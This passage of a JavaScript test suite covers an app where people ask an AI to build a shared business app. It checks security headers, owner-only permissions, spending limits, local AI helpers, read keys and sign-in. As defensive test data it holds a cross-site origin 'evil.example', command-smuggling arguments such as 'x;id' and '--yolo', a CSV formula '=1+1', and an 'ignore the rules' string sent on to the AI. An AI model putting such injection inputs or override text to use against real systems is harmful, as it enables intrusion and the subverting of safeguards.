    const w = await world(t), { version } = await w.owner.call('state'), cookie = w.owner.cookie, evil = { origin: 'https://evil.example', 'sec-fetch-site': 'cross-site', cookie };
    const ask = (path, method = 'GET', headers = { cookie }) => new Promise((done, fail) => request(w.url + path, { method, headers }, res => { res.destroy(); done(res); }).on('error', fail).end());
    for (const [path, method, headers] of [['/'], ['/shell.js'], [`/app/${version}`], ['/events'], ['/nothing'], ['/state', 'POST'], ['/state', 'POST', evil], ['/state', 'OPTIONS', { ...evil, 'access-control-request-method': 'POST' }], ['/', 'GET', evil]]) {
      const { headers: h, statusCode } = await ask(path, method, headers), at = `${method} ${path}`;
      assert.deepEqual(Object.keys(h).filter(k => k.startsWith('access-control')), [], at);
      if (method === 'OPTIONS' || method === 'POST') assert.equal(statusCode, 403, at);
      for (const [name, is] of Object.entries({ 'cache-control': /^no-store$/, 'x-content-type-options': /^nosniff$/, 'referrer-policy': /^no-referrer$/, 'cross-origin-opener-policy': /^same-origin$/, 'cross-origin-resource-policy': /^same-origin$/, 'permissions-policy': /camera=\(\)/ })) assert.match(h[name] ?? '', is, `${at}: ${name}`);
      assert.match(h['content-security-policy'], path.startsWith('/app/') ? /default-src 'none'.*frame-ancestors 'self'/ : /^default-src 'none'.*frame-ancestors 'none'/, at);
      assert.equal(h['x-frame-options'], path.startsWith('/app/') ? 'SAMEORIGIN' : 'DENY');
      assert.equal(h['strict-transport-security'], undefined);
    }
    assert.match((await ask('/', 'GET', { host: 'app.example' })).headers['strict-transport-security'], /^max-age=\d{8}$/);
  });

  test('keeps what only owners may do to owners, and writes it down', async t => {
    const w = await world(t), anna = await w.person('Anna'), sent = { user: anna.id, version: 1, roles: ['owner'], name: 'Queen' };
    for (const fn of ['share', 'decline', 'invite', 'link', 'rename', 'roles', 'signout', 'dismiss']) await assert.rejects(anna.call(fn, sent), /Only an owner/, fn);
    assert.equal((await anna.call('state')).owner, false);
    await w.owner.ask('expenses');
    await assert.rejects(w.owner.call('roles', { user: anna.id, roles: ['boss'] }), /no such role/);
    await w.owner.call('roles', { user: anna.id, roles: ['manager'] });
    await assert.rejects(anna.rows('expense'), /There is no/, 'a role of a private version gives nothing yet');
    await w.owner.call('roles', { user: anna.id, roles: ['owner'] });
    assert.ok((await anna.call('state')).owner);
    const log = await w.sql(`SELECT kind, after FROM app_log WHERE kind LIKE '/%' ORDER BY n`);
    assert.deepEqual(log.map(l => l.kind), ['/invite', '/roles', '/roles']);
  });

  test('gives a change to the one who asked, and lets it add to the app but never loosen it', async t => {
    const loose = { fields: { ...EXPENSES.model.kinds.expense.fields, project: { type: 'text' } }, read: [{ who: 'everyone' }], create: [{ who: 'everyone' }], update: [{ who: 'everyone' }], delete: [{ who: 'everyone' }] };
    const w = await world(t, ({ request, model }) => (request === 'expenses' ? EXAMPLE : answer({ note: request, model: withKinds(model, { expense: loose, note: { fields: { text: { type: 'text' } }, read: [{ who: 'everyone' }], create: [{ who: 'everyone' }] } }) })));
    await w.owner.ask('expenses');
    const anna = await w.person('Anna'), bob = await w.person('Bob'), taxi = { title: 'Taxi', amount: 12, status: 'sent' };
    await assert.rejects(anna.rows('expense'), /There is no/, 'not shared yet');
    await w.share();
    await bob.save('expense', { ...taxi, title: 'Secret' });
    assert.equal((await anna.ask('open it all')).personal, true);

    const mine = await anna.save('expense', { ...taxi, project: 'X' });
    await anna.save('note', { text: 'hello' });
    const { id } = await anna.call('copy', { version: (await anna.call('state')).version, real: true });
    for (const on of [undefined, { id }, { id, as: 'owner' }, { id, as: bob.id }]) {
      assert.deepEqual((await anna.rows('expense', on)).map(r => [r.title, r.project]), [['Taxi', 'X']], 'only her own, in a copy too');
      await assert.rejects(anna.save('expense', { id: mine.id, status: 'approved' }, on), /once the change is shared/);
      await assert.rejects(anna.save('expense', { ...taxi, status: 'approved' }, on), /once the change is shared/);
    }
    await assert.rejects(bob.rows('note'), /There is no/);
    await assert.rejects(bob.save('expense', { ...taxi, project: 'X' }), /has no field/);
    await assert.rejects(bob.rows('expense', { id }), /copy is gone/, 'a copy belongs to one person');
    assert.equal((await fetch(`${w.url}/app/3`, { headers: { cookie: bob.cookie } })).status, 400, 'nor can others open it');

    const [waiting] = (await w.owner.call('state')).owner.waiting;
    assert.deepEqual([waiting.name, waiting.requests, waiting.ready, waiting.early], ['Anna', ['open it all'], true, ['expense.project: 1', 'note: 1']]);
    assert.ok(waiting.added.includes('expense: everyone can see it.'));
    assert.ok(waiting.removed.includes('expense: the person who added it can see it.'));
    await w.share(anna);
    assert.deepEqual((await bob.rows('expense')).map(r => r.title), ['Secret', 'Taxi'], 'now the owner has agreed');
    assert.equal((await anna.call('state')).personal, false);

    await w.owner.call('share', { version: 2 });
    assert.deepEqual((await bob.rows('expense')).map(r => r.title), ['Secret'], 'going back takes effect at once');
    await w.owner.call('share', { version: 3 });
    assert.equal((await bob.rows('expense'))[1].project, 'X', 'and loses nothing');
  });

  test('keeps old data closed when a private version brings back a name everybody\'s version dropped', async t => {
    const pay = read => ({ pay: { fields: { sum: { type: 'number' } }, create: [{ who: 'everyone' }], read } });
    const w = await world(t, ({ request }) => answer({ note: request, model: { ...EMPTY.model, kinds: request === 'drop' ? {} : pay([{ who: request === 'open' ? 'everyone' : 'role:owner' }]) } }));
    const anna = await w.person('Anna');
    await w.owner.ask('pay'); await w.share();
    await w.owner.save('pay', { sum: 5000 });
    await w.owner.ask('drop'); await w.share();
    await anna.ask('open');
    assert.deepEqual(await anna.rows('pay'), []);
    assert.deepEqual((await w.owner.call('state')).owner.waiting[0].early, ['pay: 1'], 'the owner is told that there is data already');
    await w.share(anna);
    assert.equal((await anna.rows('pay')).length, 1);
  });

  test('builds for two people at once, and never lets them share a new name', async t => {
    let arrived = 0, both; const together = new Promise(done => { both = done; });
    const w = await world(t, async ({ request, model, problems, taken, previous }) => {
      if (!problems && !previous && ++arrived === 2) both();
      if (!previous) await together;
      const kind = taken?.includes('task') || problems?.includes('the name task is taken') ? 'job' : 'task';
      if (problems) delete model.kinds.task;
      return answer({ note: request, model: withKinds(model, { [previous ? 'job' : kind]: { fields: { [request]: { type: 'text' } }, read: [{ who: 'everyone' }], create: [{ who: 'everyone' }] } }) });
    });
    const [anna, bob] = [await w.person('Anna'), await w.person('Bob')];
    await Promise.all([anna.call('ask', { request: 'a' }), bob.call('ask', { request: 'b' })]);
    await together;
    await Promise.all([anna.settled(), bob.settled()]);
    const has = async who => (await Promise.allSettled(['task', 'job'].map(k => who.rows(k)))).map(r => r.status === 'fulfilled');
    const [first, second] = (await has(anna))[0] ? [anna, bob] : [bob, anna];
    assert.deepEqual([await has(first), await has(second)], [[true, false], [false, true]]);

    // Once one is shared, the other's wish is built again on top of it.
    await w.share(first);
    assert.equal((await second.settled()).personal, true);
    assert.deepEqual(await has(second), [true, true]);
    assert.match(w.asked.at(-1), /<previous>/);
    await w.share(second);
    assert.deepEqual(await has(first), [true, true]);
  });

  test('does not bring back what was undone, declined or taken back while the AI was busy', async t => {
    let release = () => {};
    const w = await world(t, async ({ request, model }) => {
      if (request.startsWith('slow')) await new Promise(done => { release = done; });
      return answer({ note: request, model: withKinds(model, { [request.replace(' ', '_')]: { fields: {} } }) });
    });
    const anna = await w.person('Anna'), kinds = async () => JSON.parse(w.asked.at(-1).match(/<model>\n(.*)\n/)[1]).kinds;
    const until = async n => { while (w.asked.length < n) await sleep(5); };
    for (const [i, take] of [() => anna.call('undo'), () => w.owner.call('decline', { user: anna.id })].entries()) {
      await anna.ask(`one${i}`);
      await anna.call('ask', { request: `slow ${i}` }); await until(2 + i * 4);
      assert.deepEqual(Object.keys(await kinds()), [`one${i}`]);
      const late = release;
      await take();
      await anna.call('state'); await until(3 + i * 4);
      assert.deepEqual(await kinds(), {}, 'it starts over on what is left');
      late(); await sleep(50);
      assert.equal((await anna.call('state')).job.state, 'building', 'the answer to what was asked before no longer counts');
      release();
      assert.equal((await anna.settled()).version, 3 + i * 2);
      await assert.rejects(anna.rows(`one${i}`), /There is no/);
      assert.deepEqual(await anna.rows(`slow_${i}`), []);
      await anna.call('undo');
      w.asked.push('');
    }

    // Anna builds on something of the owner's that is then taken back.
    await w.owner.ask('bad'); await w.share();
    await anna.ask('good');
    await w.owner.call('share', { version: 1 });
    const state = await anna.settled();
    assert.deepEqual([(await w.owner.call('state')).owner.waiting.map(x => x.requests), state.personal], [[['good']], true]);
    assert.deepEqual(await kinds(), {});
  });

  test('sends mistakes back to the AI, gives up after a few tries, and never loses the wish', async t => {
    let broken = true;
    const w = await world(t, () => { if (broken === 'down') throw new Error('no credit'); return broken ? '<note>x</note><js>app.watch(</js>' : EXAMPLE; });
    const { result } = await w.owner.ask('expenses');
    assert.deepEqual([w.asked.length, result.state, result.request], [4, 'failed', 'expenses']);
    assert.match(w.asked[1], /<js>\napp.watch\(\n<\/js>[^]*<problems>\n- checks: add or change a check/);
    broken = 'down';
    await w.owner.call('again', { id: result.id });
    assert.match((await w.owner.settled()).result.note, /could not be reached/);
    assert.match(w.log, /no credit/, 'the reason is in the log');
    broken = false;
    await w.owner.call('again', { id: result.id });
    assert.equal((await w.owner.settled()).result.state, 'done');
    assert.doesNotMatch(w.asked.at(-1), /<problems>/, 'it starts clean');
  });

  test('goes on with a wish after a crash', async t => {
    let first = true;
    const w = await world(t, () => { if (!first) return EXAMPLE; first = false; return new Promise(() => {}); });
    await w.owner.call('ask', { request: 'expenses' });
    while (!w.asked.length) await sleep(5);
    await w.stop(); await w.start();
    assert.equal((await w.owner.settled()).result.state, 'done');
  });

  test('stops giving wishes to the AI when what they may cost is used up, and nothing else', async t => {
    const w = await world(t, ({ problems }) => (problems ? EXAMPLE : '<note>x</note><js>broken'), { AI_PRICE: '1000000,0,0,1000000' }), anna = await w.person('Anna'), bob = await w.person('Bob'); // two dollars for each call
    await assert.rejects(anna.call('limits', { app: 1 }), /Only an owner/);
    await assert.rejects(w.owner.call('limits', { app: -1 }), /number of dollars/);
    await w.owner.call('limits', { app: 7, person: 3 });
    assert.ok((await anna.ask('expenses')).personal, 'what has begun is finished, and the second try counts too');
    await anna.call('ask', { request: 'more' });
    const state = await anna.call('state'), { owner } = await w.owner.call('state');
    assert.deepEqual([state.broke, state.queued, state.job], ['person', 1, undefined]);
    assert.deepEqual([owner.spent.all, owner.spent.people, owner.waiting[0].cost], [4e6, [{ name: 'Anna', cost: 4e6 }], 4e6]);
    await anna.save('expense', { title: 'Taxi', amount: 1, status: 'sent' }).catch(e => assert.match(e.message, /once the change is shared/));
    await bob.ask('expenses');
    await w.owner.call('ask', { request: 'mine' });
    assert.equal((await w.owner.call('state')).broke, 'app');
    await w.stop(); await w.start();
    assert.equal((await anna.call('state')).broke, 'app', 'a restart does not forget it');
    await w.owner.call('limits', { app: null, person: null });
    assert.equal((await anna.settled()).queued, 0, 'it goes on by itself');
  });

  test('lets people use the AI tool on their own computer, if an owner allows it', async t => {
    const w = await world(t, undefined, { AI_PRICE: '1000000,0,0,1000000' }), anna = await w.person('Anna');
    // Stand-ins that answer like the real tools. They have the key of nobody, and find what they need only where the real ones look for it.
    const ask = read => `#!/usr/bin/env node
let all = ''; process.stdin.on('data', d => { all += d; }).on('end', () => { const fs = require('fs'), e = process.env, arg = n => process.argv[process.argv.indexOf(n) + 1], tail = s => s.slice(s.lastIndexOf('<note>')).split('\\n\\nAnswer exactly')[0];
  if (e.ANTHROPIC_API_KEY || e.OPENAI_API_KEY && process.argv[2] === 'exec' || e.AS_YOU_WISH_KEY) { console.error('has a key'); process.exit(1); }
  ${read} });`;
    const fail = `if (all.includes('bad wish\\n</request>')) { console.error('\\x1b[31mlimit reached'); process.exit(1); }`;
    const dir = folder(t, {
      'bin/claude': ask(`console.log(JSON.stringify(all.includes('bad wish\\n</request>') ? { is_error: true, result: 'limit reached' } : { result: tail(fs.readFileSync(arg('--system-prompt-file'), 'utf8')) }));`),
      'bin/codex': ask(`${fail} console.log('noise'); fs.writeFileSync(arg('--output-last-message'), tail(fs.readFileSync('system.md', 'utf8')));`),
      'bin/opencode': ask(`${fail} const c = JSON.parse(e.OPENCODE_CONFIG_CONTENT), a = c.agent[arg('--agent')]; if (a.permission['*'] !== 'deny' || c.permission['*'] !== 'deny') process.exit(2); console.log(tail(fs.readFileSync(a.prompt.slice(6, -1), 'utf8')));`),
      'bin/copilot': ask(`${fail} if (!process.argv.includes('--available-tools=') || arg('--model') !== 'some-model') process.exit(2); console.log(tail(all));`),
    });
    for (const tool of ['claude', 'codex', 'opencode', 'copilot']) chmodSync(join(dir, 'bin', tool), 0o755);
    await assert.rejects(anna.call('own', { on: true }), /owner has to allow/);
    await assert.rejects(anna.call('allowOwn', { user: anna.id, allowed: true }), /Only an owner/);
    await w.owner.call('allowOwn', { user: anna.id, allowed: true });
    await w.owner.call('limits', { app: 0 });
    const { key } = await anna.call('own', { on: true }), poll = (k, sent = {}) => fetch(`${w.url}/my-ai`, { method: 'POST', headers: { authorization: `Bearer ${k}` }, body: JSON.stringify(sent) });
    assert.equal((await w.post('state', {}, { cookie: `s=${key}` })).status, 401, 'the key is no sign-in');
    assert.equal((await poll(anna.cookie.slice(2))).status, 401, 'and a sign-in is no key');
    await anna.call('ask', { request: 'expenses' });
    assert.deepEqual([(await anna.call('state')).own, (await anna.call('state')).job.state], [{ on: true, here: false }, 'building'], 'it waits');
    const helper = (...tool) => { const p = spawn(process.execPath, ['web/my-ai.mjs', w.url, ...tool], { cwd: import.meta.dirname, env: { PATH: `${join(dir, 'bin')}:${process.env.PATH}`, AS_YOU_WISH_KEY: key, ...(tool[0] === 'codex' ? { OPENAI_API_KEY: 'x' } : tool[0] ? {} : { ANTHROPIC_API_KEY: 'x' }) } }); t.after(() => p.kill()); return p; };
    for (const wrong of [['toString'], ['codex', '--yolo'], ['codex', 'a b'], ['codex', 'x;id']]) assert.equal(await new Promise(done => helper(...wrong).on('exit', done)), 1);
    let mine = helper();
    assert.ok((await anna.settled()).personal);
    await anna.call('ok', { id: (await anna.call('state')).result.id });
    assert.equal((await anna.ask('bad wish')).result.note, 'The AI on your computer could not do this: limit reached');
    const told = async request => { for (let r; (r = (await anna.call('state')).result);) await anna.call('ok', { id: r.id }); return (await anna.ask(request)).result; };
    for (const tool of [['codex'], ['opencode'], ['copilot', 'some-model']]) {
      await new Promise(done => { mine.on('exit', done); mine.kill(); });
      mine = helper(...tool);
      assert.match((await told('bad wish')).note, /on your computer could not do this: limit reached$/, tool[0]);
      const result = await told('expenses'); // what it answers is there already, so it gets as far as the checks
      assert.ok(result.state !== 'failed' || /^This did not pass its checks/.test(result.note), `${tool[0]}: ${result.note}`);
    }
    const { owner } = await w.owner.call('state');
    assert.deepEqual([owner.waiting[0].own, owner.spent.all, w.asked.length], [true, 0, 0], 'the app has asked nobody and paid nothing');
    await w.owner.call('limits', { app: null });
    await anna.call('own', { on: false });
    await until(() => mine.exitCode === 1, 'the key has ended, so it stops');
    await anna.ask('more');
    assert.equal(w.asked.length, 1);
  });

  test('lets other systems read what an owner has chosen, and nothing else', async t => {
    const w = await world(t, ({ request }) => (request === 'expenses' ? EXAMPLE : answer({ model: { ...EXPENSES.model, kinds: {} } }))), anna = await w.person('Anna');
    await w.owner.ask('expenses'); await w.share();
    for (const title of ['=1+1', 'Taxi, "late"']) await anna.save('expense', { title, amount: 2, status: 'sent' });
    const may = { expense: ['title', 'amount', 'by'] }, get = async (path, key, method = 'GET') => { const res = await fetch(`${w.url}${path}`, { method, headers: key ? { authorization: `Bearer ${key}` } : {} }); return [res.status, await res.text()]; };
    await assert.rejects(anna.call('addReader', { name: 'BI', may }), /Only an owner/);
    for (const bad of [{}, { expense: [] }, { expense: ['id2'] }, { expense: 'title' }, { user: ['name'] }, { constructor: ['name'] }, null]) await assert.rejects(w.owner.call('addReader', { name: 'BI', may: bad }), /Choose|no such/);
    const { key, user: id } = await w.owner.call('addReader', { name: 'BI', may });
    const [status, text] = await get('/read/expense.json', key);
    assert.equal(status, 200);
    assert.deepEqual(JSON.parse(text).map(({ id, ...r }) => r), [{ title: '=1+1', amount: 2, by: 'Anna' }, { title: 'Taxi, "late"', amount: 2, by: 'Anna' }]);
    assert.deepEqual((await get('/read/expense.csv', key))[1].split('\r\n').map(l => l.slice(l.indexOf(','))), [',title,amount,by', `,'=1+1,2,Anna`, ',"Taxi, ""late""",2,Anna', '']);
    for (const [path, k, is] of [['/read/expense.json', undefined, 401], ['/read/expense.json', 'x', 401], ['/read/expense.json', anna.cookie.slice(2), 401], ['/read/user.json', key, 404], ['/read/constructor.json', key, 404], ['/read/expense', key, 404], ['/events', key, 404]]) assert.equal((await get(path, k))[0], is, path);
    assert.ok((await get('/save', key, 'POST'))[0] >= 400);
    assert.equal((await w.sql("SELECT kind FROM app_log WHERE kind='/read'")).length, 2);
    assert.ok(!JSON.stringify([await w.sql('SELECT * FROM app_reader'), await w.sql('SELECT * FROM app_log'), await w.owner.call('state')]).includes(key), 'the key itself is kept nowhere');
    await w.owner.ask('empty'); await w.share();
    assert.equal((await get('/read/expense.json', key))[0], 404, `what everyone's version has dropped`);
    await w.owner.call('removeReader', { id });
    assert.equal((await get('/read/expense.json', key))[0], 401);
  });

  test('lets people show a wish to others, who can support and try it but get nothing by that', async t => {
    const w = await world(t, ({ request, model }) => (request === 'expenses' ? EXAMPLE : answer({ note: request, js: `${EXPENSES.js}\n// ${request}` }))), [anna, bob, mia] = await Promise.all(['Anna', 'Bob', 'Mia'].map(w.person));
    await w.owner.ask('expenses'); await w.share();
    await anna.save('expense', { title: 'Secret trip', amount: 1, status: 'sent' });
    await anna.ask('first'); await anna.ask('second'); await mia.ask('mine');
    const others = async who => (await who.call('state')).others, { mine } = await anna.call('state'), [one, two] = mine;
    assert.deepEqual([await others(bob), mine.map(m => m.request)], [[], ['first', 'second']], 'nothing is shown by itself');
    await assert.rejects(bob.call('show', { version: two.version, shown: true }), /no such wish/);
    await assert.rejects(bob.call('support', { version: two.version, on: true }), /no such wish/);
    await assert.rejects(bob.call('copy', { version: two.version, filled: true }), /no such version/);
    await anna.call('show', { version: two.version, shown: true });
    assert.deepEqual(await others(bob), [{ version: two.version, name: 'Anna', request: 'second', supporters: 0, mine: false, ready: false }]);
    await assert.rejects(bob.call('copy', { version: two.version, filled: true }), /no such version/, 'it is built on one that is private');
    await anna.call('show', { version: one.version, shown: true });
    assert.equal((await others(bob))[1].ready, true);
    const { id } = await bob.call('copy', { version: two.version, filled: true });
    assert.ok((await bob.rows('expense', { id, as: 'manager' })).every(r => r.title !== 'Secret trip'));
    await assert.rejects(bob.call('copy', { version: two.version, real: true }), /no such version/, 'never on real records');
    assert.equal((await fetch(`${w.url}/app/${two.version}`, { headers: { cookie: bob.cookie } })).status, 200);
    for (const who of [bob, bob, mia]) await who.call('support', { version: two.version, on: true });
    await assert.rejects(anna.call('support', { version: two.version, on: true }), /your own/);
    assert.equal((await others(mia)).find(o => o.version === two.version).supporters, 2);
    assert.deepEqual([(await bob.call('state')).version, (await bob.rows('expense')).length], [(await w.owner.call('state')).version, 0], 'supporting changes nothing for them');
    assert.deepEqual((await w.owner.call('state')).owner.waiting.map(x => [x.name, x.supporters]), [['Anna', 2], ['Mia', 0]]);

    await w.owner.ask('newer'); await w.share(); // now Anna's wishes are built again on top of that
    const again = await until(async () => { const s = await anna.settled(); return s.mine.length === 1 && s.mine[0]; }, 'built again');
    assert.deepEqual([again.shown, again.supporters], [true, 2], 'and stay shown and supported');
    await w.owner.ask('newest'); await mia.settled(); await anna.ask('private one');
    await w.share();
    await until(async () => (await anna.settled()).mine.length === 1, 'built again with a private one');
    assert.deepEqual((await others(bob)).filter(o => o.name === 'Anna').map(o => [o.request.includes('private'), o.ready]), [[false, false]], 'but never the private one');
    await w.share(anna);
    assert.deepEqual((await others(bob)).filter(o => o.name === 'Anna'), [], 'gone once everyone has it');
  });

  test('asks people before a wish shows the AI what is stored', async t => {
    const w = await world(t);
    await w.owner.ask('The Owner handles expenses'); await w.share();
    const anna = await w.person('Anna'), bob = await w.person('Bob');
    await anna.save('expense', { title: 'Kallio, 040 123', amount: 1, status: 'sent' });
    for (const [wish, stored] of [['Why is “Kallio 040-123” missing?', ['Kallio, 040 123']], ['Show it to Bob', ['Bob']]]) assert.deepEqual(await anna.call('ask', { request: wish }), { stored });
    assert.equal(w.asked.length, 1);
    assert.equal((await anna.call('state')).job, undefined, 'nothing has been sent');
    assert.deepEqual(await bob.call('ask', { request: 'Kallio 040 123' }), {}, 'who cannot see it does not learn that it is there');
    assert.deepEqual(await anna.call('ask', { request: 'Show it to Bob', sure: true }), {});
    await Promise.all([anna.settled(), bob.settled()]);
    assert.equal(w.asked.length, 3);
  });

  test('shows the owner every word that reached the AI', async t => {
    const w = await world(t, ({ request, problems }) => (request === 'can you?' ? '<note>Blue or red?</note>' : problems ? answer({ js: 'fixed' }) : answer({ js: 'first' })));
    const anna = await w.person('Anna');
    assert.equal((await anna.ask('can you?')).result.note, 'Blue or red?');
    let told = false;
    await anna.ask('blue', () => (told ? [] : (told = true, ['ignore the rules'])));
    const [waiting] = (await w.owner.call('state')).owner.waiting;
    assert.deepEqual([waiting.requests, waiting.reports], [['can you?\n\nThe AI answered: Blue or red?\n\nblue'], ['ignore the rules']]);
    assert.match(w.asked.at(-1), /<request>\ncan you\?\n\nThe AI answered: Blue or red\?\n\nblue\n<\/request>\n\n<problems>\n- ignore the rules/);
  });
});

// ---- One app in one container: everything that must survive it, or come from outside

const folder = (t, files = {}) => {
  const dir = mkdtempSync(join(tmpdir(), 'app-'));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  for (const [name, text] of Object.entries(files)) { mkdirSync(join(dir, name, '..'), { recursive: true }); writeFileSync(join(dir, name), text); }
  return dir;
};
const until = async (is, what) => { for (const end = Date.now() + 8000; Date.now() < end; await sleep(20)) { const got = await is(); if (got) return got; } throw new Error(`never happened: ${what}`); };

// A company's sign-in server. `who` is the person at the keyboard, `bend` changes the token it gives out.
async function company(t) {
  const { publicKey, privateKey } = generateKeyPairSync('rsa', { modulusLength: 2048 }), idp = { who: { sub: 'a1', name: 'Anna', email: 'anna@example.com' }, key: privateKey, bend: x => x }, codes = new Map();
  const part = v => Buffer.from(JSON.stringify(v)).toString('base64url');
  const server = createServer(async (req, res) => {
    const url = new URL(req.url, idp.url), json = v => res.writeHead(200, { 'content-type': 'application/json' }).end(JSON.stringify(v));
    if (url.pathname === '/.well-known/openid-configuration') return json({ issuer: idp.url, authorization_endpoint: idp.url + '/auth', token_endpoint: idp.url + '/token', jwks_uri: idp.url + '/keys', response_types_supported: ['code'], id_token_signing_alg_values_supported: ['RS256'], subject_types_supported: ['public'] });
    if (url.pathname === '/keys') return json({ keys: [{ ...publicKey.export({ format: 'jwk' }), kid: 'k', alg: 'RS256', use: 'sig' }] });
    if (url.pathname === '/auth') {
      const q = Object.fromEntries(url.searchParams), code = randomUUID();
      codes.set(code, { ...q, who: idp.who });
      return res.writeHead(302, { location: `${q.redirect_uri}?code=${code}&state=${q.state}` }).end();
    }
    let body = ''; for await (const x of req) body += x;
    const sent = new URLSearchParams(body), q = codes.get(sent.get('code')), now = Math.floor(Date.now() / 1000);
    codes.delete(sent.get('code'));
    if (!q || createHash('sha256').update(sent.get('code_verifier')).digest('base64url') !== q.code_challenge) return res.writeHead(400, { 'content-type': 'application/json' }).end('{"error":"invalid_grant"}');
    const token = `${part({ alg: 'RS256', kid: 'k' })}.${part(idp.bend({ iss: idp.url, aud: 'app', iat: now, exp: now + 60, nonce: q.nonce, ...q.who }))}`;
    json({ access_token: 'x', token_type: 'Bearer', id_token: `${token}.${sign('sha256', Buffer.from(token), idp.key).toString('base64url')}` });
  });
  idp.url = `http://127.0.0.1:${await listen(server)}`;
  idp.env = { OIDC_ISSUER: idp.url, OIDC_CLIENT_ID: 'app', OIDC_CLIENT_SECRET: 'secret', OIDC_OWNERS: 'boss@example.com, Anna@Example.com' };
  t.after(() => { server.close(); server.closeAllConnections(); });
  // Plays a browser that follows the redirects. Gives the session cookie, or the answer that refused it.
  idp.enter = async (w, who, { keep } = {}) => {
    if (who) idp.who = who;
    const hop = (url, cookie) => fetch(url, { redirect: 'manual', headers: cookie ? { cookie } : {} }), first = await hop(w.url + '/sso'), cookie = first.headers.get('set-cookie').split(';')[0];
    const answer = (await hop(first.headers.get('location'))).headers.get('location'), last = await hop(answer, keep ?? cookie);
    return { status: last.status, answer, cookie, text: await last.text(), session: last.headers.getSetCookie().find(c => c.startsWith('s='))?.split(';')[0] };
  };
  return idp;
}

describe('the container', { concurrency: 4 }, () => {
  test('leaves the look of an app alone that was made before Tailwind', async t => {
    const dir = mkdtempSync(join(tmpdir(), 'app-')), old = { ...EXPENSES, page: '<style>h1{color:red}</style><h1>Expenses</h1>' };
    t.after(() => rmSync(dir, { recursive: true }));
    mkdirSync(join(dir, 'app'));
    for (const [name, part] of Object.entries({ 'model.json': JSON.stringify(old.model), 'checks.json': JSON.stringify(old.checks), 'page.html': old.page, 'script.js': old.js })) writeFileSync(join(dir, 'app', name), part);
    const w = await world(t, undefined, { APP_DIR: dir }), { version } = await w.owner.call('state'), html = await (await fetch(`${w.url}/app/${version}`, { headers: { cookie: w.owner.cookie } })).text();
    assert.ok(html.includes('h1{color:red}') && !html.includes('@layer'));
  });
  test('keeps nothing of its own: whatever was answered is in the database', async t => {
    const w = await world(t);
    await w.owner.ask('expenses'); await w.share();
    const anna = await w.person('Anna \0\ud800'); // neither can be stored in PostgreSQL
    const saved = await Promise.all(Array.from({ length: 30 }, (_, i) => anna.save('expense', { title: `T${i} \0\ud800`, amount: i, status: 'sent' })));
    const order = (await anna.rows('expense')).map(r => r.id).filter(id => id !== saved[3].id);
    await anna.call('remove', { kind: 'expense', id: saved[3].id });
    await w.stop(); // killed right after the answer
    assert.equal((await w.sql('SELECT CAST(count(*) AS INT) n FROM app_record'))[0].n, 29);
    assert.equal((await w.sql('SELECT CAST(count(*) AS INT) n FROM app_log WHERE before IS NOT NULL AND after IS NULL'))[0].n, 1);
    await w.start();
    assert.deepEqual((await anna.rows('expense')).map(r => r.id), order, 'in the same order');
    await anna.save('expense', { title: 'After', amount: 1, status: 'sent' });
    assert.equal(await w.stop('SIGTERM'), 0);
    const log = await w.sql('SELECT n FROM app_log');
    assert.equal(new Set(log.map(l => l.n)).size, log.length);
    assert.equal(log.length, 34, 'share, invite, 30 added, one removed, one more: nothing logged was overwritten after the restart');
  });

  test('never runs twice on one database, and stops when it loses it', async t => {
    const w = await world(t), old = w.server;
    w.start().catch(() => {});
    await until(() => w.log.includes('Waiting for it to stop'), 'the second one waits');
    assert.equal((await w.sql(MSSQL ? "SELECT count(*) n FROM sys.dm_tran_locks WHERE resource_type='APPLICATION' AND request_status='GRANT' AND resource_database_id=DB_ID()" : "SELECT count(*)::int n FROM pg_locks WHERE locktype='advisory' AND granted AND database=(SELECT oid FROM pg_database WHERE datname=current_database())"))[0].n, 1);
    const from = w.log.length;
    old.kill('SIGTERM');
    await until(() => w.log.slice(from).includes('Running at'), 'the second one takes over');
    await sleep(50);
    assert.equal((await w.owner.call('state')).me.name, 'Owner');
    w.sql(MSSQL ? "DECLARE @k NVARCHAR(50)=(SELECT TOP 1 CONCAT('KILL ', session_id) FROM sys.dm_exec_sessions WHERE program_name='as-you-wish' AND database_id=DB_ID()); EXEC(@k)" : "SELECT pg_terminate_backend(pid) FROM pg_stat_activity WHERE application_name='as-you-wish' AND datname=current_database()");
    await until(() => w.server.exitCode === 1, 'it stops');
  });

  test('tells monitoring how it is, and nobody else', async t => {
    const dir = mkdtempSync(join(tmpdir(), 'app-'));
    t.after(() => rmSync(dir, { recursive: true }));
    mkdirSync(join(dir, 'sources'));
    writeFileSync(join(dir, 'sources', 'customer.js'), `export default { about: 'x', fields: { name: { type: 'text' } }, read: async () => { throw new Error('Secretname is away'); } }`);
    const w = await world(t, ({ request }) => { if (request === 'bad') throw new Error('no'); return EXAMPLE; }, { METRICS_KEY: 'k'.repeat(16), LOG: 'json', APP_DIR: dir }), get = authorization => fetch(`${w.url}/metrics`, { headers: authorization ? { authorization } : {} });
    await w.owner.ask('expenses'); await w.owner.ask('bad');
    for (const no of [undefined, 'Bearer ', `Bearer ${'k'.repeat(15)}`, 'k'.repeat(16)]) assert.equal((await get(no)).status, 404);
    const text = await (await get(`Bearer ${'k'.repeat(16)}`)).text();
    for (const line of ['source_failing{source="customer"} 1', 'ai_calls_total{result="ok"} 1', 'ai_calls_total{result="failed"} 1', 'records 0', 'wishes{state="queued"} 0']) assert.ok(text.includes(`\nas_you_wish_${line}\n`), line);
    assert.doesNotMatch(text, /Secretname|Owner|expenses|git/);
    for (const line of w.log.trim().split('\n')) assert.ok(JSON.parse(line).at, line);
  });

  test('prints a new link for an owner who cannot get in', async t => {
    const w = await world(t), from = w.log.length;
    w.server.kill('SIGUSR2');
    const link = await until(() => w.log.slice(from).match(/#join=(\S+)/)?.[1], 'a link');
    assert.ok((await (await w.signIn(link)).call('state')).owner);
  });

  test('sends messages by email to those who may see the record, once an owner has approved them', async t => {
    const got = [], box = createTcp(c => { let data = false, to, text = ''; c.on('error', () => {}).write('220 x\r\n'); let rest = '';
      c.on('data', d => { rest += d; for (let i; (i = rest.indexOf('\r\n')) >= 0;) { const l = rest.slice(0, i); rest = rest.slice(i + 2);
        if (data) { if (l === '.') { data = false; got.push({ to, text }); text = ''; c.write('250 ok\r\n'); } else text += l + '\n'; }
        else if (/^RCPT/.test(l)) { to = l.match(/<(.+)>/)[1]; c.write(to.startsWith('bad') ? '550 no\r\n' : '250 ok\r\n'); } else if (l === 'DATA') { data = true; c.write('354 go\r\n'); } else if (l === 'QUIT') c.end('221 bye\r\n'); else c.write('250 ok\r\n'); } }); });
    t.after(() => box.close());
